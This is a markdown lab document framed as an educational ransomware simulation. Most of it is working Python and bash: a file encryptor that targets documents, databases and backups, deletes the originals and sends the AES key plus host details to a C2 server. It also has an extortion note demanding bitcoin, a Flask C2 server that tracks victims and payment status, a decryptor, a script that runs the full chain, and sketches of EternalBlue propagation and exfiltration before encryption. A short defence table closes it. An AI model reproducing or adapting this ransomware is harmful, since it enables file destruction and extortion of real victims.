# Ransomware Simulation — Lab

## Overview

Understand ransomware end-to-end: file encryption, key generation, C2 communication, and decryption. All on your **own files in a sandboxed directory**.

**WARNING: Never run outside a dedicated VM or sandbox. This WILL encrypt files.**

---

## 1. The Encryptor

### Simple file encryptor (Python)

```python
#!/usr/bin/env python3
# encryptor.py — Educational ransomware simulation

import os
import sys
from Crypto.Cipher import AES, ChaCha20
from Crypto.Random import get_random_bytes
from Crypto.Protocol.KDF import scrypt
import base64
import requests
import json
import platform
import uuid

TARGET_DIR = sys.argv[1] if len(sys.argv) > 1 else "./test_files"
C2_URL = "http://YOUR_C2:8080"  # Change to your C2
EXTENSIONS = [".txt", ".doc", ".docx", ".pdf", ".jpg", ".png", 
              ".xls", ".xlsx", ".ppt", ".pptx", ".zip", ".rar",
              ".sql", ".db", ".sqlite", ".mdb", ".bak", ".conf"]

def generate_key():
    # Generate a random key and IV
    key = get_random_bytes(32)  # AES-256
    iv = get_random_bytes(16)   # CBC mode
    return key, iv

def encrypt_file(filepath, key, iv):
    try:
        with open(filepath, "rb") as f:
            plaintext = f.read()
        
        cipher = AES.new(key, AES.MODE_CBC, iv)
        # PKCS7 padding
        pad_len = 16 - (len(plaintext) % 16)
        plaintext += bytes([pad_len] * pad_len)
        
        ciphertext = cipher.encrypt(plaintext)
        
        with open(filepath + ".encrypted", "wb") as f:
            f.write(ciphertext)
        
        os.remove(filepath)
        return True
    except:
        return False

def encrypt_directory(target_dir, key, iv):
    encrypted_count = 0
    for root, dirs, files in os.walk(target_dir):
        # Skip system directories
        if any(skip in root for skip in ["/proc", "/sys", "/dev", "/run"]):
            continue
        
        for file in files:
            if any(file.endswith(ext) for ext in EXTENSIONS):
                filepath = os.path.join(root, file)
                if encrypt_file(filepath, key, iv):
                    encrypted_count += 1
                    print(f"[+] Encrypted: {filepath}")
    
    return encrypted_count

def get_system_info():
    return {
        "hostname": platform.node(),
        "user": os.getenv("USER", "unknown"),
        "os": f"{platform.system()} {platform.release()}",
        "arch": platform.machine(),
        "user_id": str(uuid.uuid4())
    }

def send_to_c2(key, iv, system_info):
    key_b64 = base64.b64encode(key + iv).decode()
    try:
        r = requests.post(f"{C2_URL}/ransom/report", json={
            "key": key_b64,
            "system": system_info,
            "timestamp": str(datetime.datetime.now())
        }, timeout=10)
        return True
    except:
        # Fallback: save key locally (in real ransomware, never)
        with open("/tmp/.key_backup", "wb") as f:
            f.write(key + iv)
        return False

def drop_ransom_note(target_dir):
    note = """
    ====================================
    YOUR FILES HAVE BEEN ENCRYPTED
    ====================================
    
    All your documents, photos, databases and other important files
    have been encrypted with AES-256-CBC.
    
    To recover your files, send 0.1 BTC to:
    bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
    
    After payment, contact us at:
    ransom@protonmail.com
    with your unique ID shown below.
    
    Do NOT attempt to decrypt files yourself.
    Do NOT contact law enforcement.
    Do NOT restore from backup (we have your backups too).
    
    Your ID: UNIQUE_ID_HERE
    ====================================
    """
    
    with open(os.path.join(target_dir, "README_RANSOM.txt"), "w") as f:
        f.write(note)

if __name__ == "__main__":
    import datetime
    
    print("[*] Generating encryption key...")
    key, iv = generate_key()
    
    print(f"[*] Encrypting files in: {TARGET_DIR}")
    count = encrypt_directory(TARGET_DIR, key, iv)
    
    print(f"[*] Encrypted {count} files")
    
    print("[*] Collecting system information...")
    info = get_system_info()
    
    print("[*] Sending key to C2...")
    send_to_c2(key, iv, info)
    
    print("[*] Dropping ransom note...")
    drop_ransom_note(TARGET_DIR)
    
    print("[+] Done.")
```

---

## 2. The Decryptor

```python
#!/usr/bin/env python3
# decryptor.py — Recover files encrypted by the simulation

import os
import sys
from Crypto.Cipher import AES
from Crypto.Protocol.KDF import scrypt
import base64

TARGET_DIR = sys.argv[1] if len(sys.argv) > 1 else "./test_files"
KEY_FILE = sys.argv[2] if len(sys.argv) > 2 else "/tmp/.key_backup"

def decrypt_file(filepath, key, iv):
    try:
        with open(filepath, "rb") as f:
            ciphertext = f.read()
        
        cipher = AES.new(key, AES.MODE_CBC, iv)
        plaintext = cipher.decrypt(ciphertext)
        
        # Remove PKCS7 padding
        pad_len = plaintext[-1]
        plaintext = plaintext[:-pad_len]
        
        original_path = filepath.replace(".encrypted", "")
        with open(original_path, "wb") as f:
            f.write(plaintext)
        
        os.remove(filepath)
        return True
    except:
        return False

def decrypt_directory(target_dir, key, iv):
    decrypted = 0
    for root, dirs, files in os.walk(target_dir):
        for file in files:
            if file.endswith(".encrypted"):
                filepath = os.path.join(root, file)
                if decrypt_file(filepath, key, iv):
                    decrypted += 1
                    print(f"[+] Decrypted: {filepath}")
    return decrypted

def load_key(key_file):
    with open(key_file, "rb") as f:
        data = f.read()
    return data[:32], data[32:48]  # key, iv

if __name__ == "__main__":
    if os.path.exists(KEY_FILE):
        key, iv = load_key(KEY_FILE)
        print(f"[*] Loading key from {KEY_FILE}")
    else:
        print("[-] Key file not found. Enter key manually:")
        key_b64 = input("Key (base64): ")
        data = base64.b64decode(key_b64)
        key, iv = data[:32], data[32:48]
    
    print(f"[*] Decrypting files in: {TARGET_DIR}")
    count = decrypt_directory(TARGET_DIR, key, iv)
    print(f"[+] Decrypted {count} files")
```

---

## 3. The C2 Server (Key Collection)

```python
#!/usr/bin/env python3
# c2_ransom.py — Ransomware C2 server

from flask import Flask, request, jsonify
import sqlite3
import datetime

app = Flask(__name__)
DB = "ransom_c2.db"

def init_db():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""CREATE TABLE IF NOT EXISTS victims (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id TEXT UNIQUE,
        hostname TEXT,
        user TEXT,
        os TEXT,
        key_b64 TEXT,
        reported_at TEXT,
        paid INTEGER DEFAULT 0
    )""")
    conn.commit()
    conn.close()

init_db()

@app.route("/ransom/report", methods=["POST"])
def report():
    data = request.json
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""INSERT OR REPLACE INTO victims
        (user_id, hostname, user, os, key_b64, reported_at)
        VALUES (?, ?, ?, ?, ?, ?)""",
        (data["system"]["user_id"], data["system"]["hostname"],
         data["system"]["user"], data["system"]["os"],
         data["key"], data["timestamp"]))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})

@app.route("/admin/victims", methods=["GET"])
def list_victims():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT user_id, hostname, user, os, reported_at, paid FROM victims")
    victims = c.fetchall()
    conn.close()
    return jsonify({"victims": [{
        "user_id": v[0], "hostname": v[1], "user": v[2],
        "os": v[3], "reported_at": v[4], "paid": bool(v[5])
    } for v in victims]})

@app.route("/admin/decrypt_key/<user_id>", methods=["GET"])
def get_key(user_id):
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT key_b64 FROM victims WHERE user_id=?", (user_id,))
    row = c.fetchone()
    conn.close()
    if row:
        return jsonify({"key": row[0]})
    return jsonify({"error": "not found"}), 404

@app.route("/admin/mark_paid/<user_id>", methods=["POST"])
def mark_paid(user_id):
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("UPDATE victims SET paid=1 WHERE user_id=?", (user_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080, debug=False)
```

---

## 4. Ransomware Kill Chain Lab

```bash
#!/bin/bash
# Ransomware simulation lab

echo "========================================="
echo "Ransomware Simulation Lab"
echo "========================================="
echo "WARNING: Only run in sandboxed directory!"
echo ""

# 1. Create test files
echo "[*] Creating test files..."
mkdir -p /tmp/ransom_test/{docs,photos,db}
for i in $(seq 1 10); do
    echo "This is document $i with sensitive data" > /tmp/ransom_test/docs/doc$i.txt
done
for i in $(seq 1 5); do
    python3 -c "
from PIL import Image
img = Image.new('RGB', (100,100), color='red')
img.save('/tmp/ransom_test/photos/photo$i.png')
" 2>/dev/null || echo "photo$i" > /tmp/ransom_test/photos/photo$i.txt
done
echo "CREATE TABLE users (id INT, name TEXT);" > /tmp/ransom_test/db/database.sql
echo "Test config" > /tmp/ransom_test/db/config.ini

echo "[*] Test files created:"
find /tmp/ransom_test -type f | wc -l

# 2. Start C2 server
echo ""
echo "[*] Starting C2 server on port 8080..."
python3 c2_ransom.py &
C2_PID=$!
sleep 2

# 3. Run encryptor
echo ""
echo "[*] Running encryptor..."
python3 encryptor.py /tmp/ransom_test

echo ""
echo "[*] Checking encrypted files:"
find /tmp/ransom_test -name "*.encrypted" | wc -l

# 4. Show ransom note
echo ""
echo "[*] Ransom note:"
cat /tmp/ransom_test/README_RANSOM.txt 2>/dev/null

# 5. Check C2 for key
echo ""
echo "[*] Checking C2 for captured key..."
curl -s http://localhost:8080/admin/victims | python3 -m json.tool 2>/dev/null

# 6. Get the key and decrypt
echo ""
echo "[*] Retrieving decryption key..."
USER_ID=$(curl -s http://localhost:8080/admin/victims | python3 -c "import sys,json; print(json.load(sys.stdin)['victims'][0]['user_id'])" 2>/dev/null)
if [ -n "$USER_ID" ]; then
    KEY=$(curl -s "http://localhost:8080/admin/decrypt_key/$USER_ID" | python3 -c "import sys,json; print(json.load(sys.stdin)['key'])" 2>/dev/null)
    echo "[+] Key retrieved: ${KEY:0:20}..."
    
    echo ""
    echo "[*] Decrypting files..."
    echo "$KEY" > /tmp/.key_backup_decoded
    python3 -c "
import base64
data = base64.b64decode('$KEY')
with open('/tmp/.key_backup', 'wb') as f:
    f.write(data)
"
    python3 decryptor.py /tmp/ransom_test /tmp/.key_backup
fi

# Cleanup
echo ""
echo "[*] Cleaning up..."
kill $C2_PID 2>/dev/null
rm -rf /tmp/ransom_test /tmp/.key_backup /tmp/.key_backup_decoded ransom_c2.db

echo ""
echo "[+] Lab complete. All files encrypted and decrypted successfully."
```

---

## 5. Ransomware Variants

### WannaCry-style (EternalBlue propagation)

```python
# Uses MS17-010 (EternalBlue) to spread across network
# Encrypts files, drops DoublePulsar backdoor
# Kill switch: domain registration check

import smbprotocol

def exploit_eternalblue(target_ip):
    # MS17-010 SMB exploit
    # If successful, deploy encryptor via DoublePulsar
    pass
```

### LockBit-style (automated exfiltration)

```python
# Before encryption, exfiltrate sensitive files to C2
# Data exfiltration as leverage for double extortion

def exfiltrate_before_encrypt(target_dir):
    sensitive_extensions = [".sql", ".db", ".xls", ".xlsx", ".pdf"]
    for ext in sensitive_extensions:
        files = find_files(target_dir, ext)
        for file in files:
            upload_to_c2(file)
```

---

## 6. Ransomware Defense

| Defense | How it works |
|---|---|
| Regular backups (3-2-1 rule) | Restore without paying |
| Offline backups | Ransomware can't reach them |
| AppLocker / allowlisting | Block unknown executables |
| EDR (CrowdStrike, SentinelOne) | Detect ransomware behavior patterns |
| Ransomware-specific decryption tools | NoMoreRansom.org |
| Network segmentation | Contain spread |
| Least privilege | User accounts can't encrypt shared drives |
| Disable SMBv1 | Prevent EternalBlue propagation |
| Email filtering | Block phishing (initial access vector) |

---

## Security Notes

- **Only run in a sandboxed VM** — this code WILL encrypt your files
- **Real ransomware** uses: persistent C2, measured boot encryption, deleting shadow copies, killing backup services
- **Do not deploy** against real targets — this is for education only
- After this lab: run `vboxmanage snapshot` before testing, verify your backup strategy works
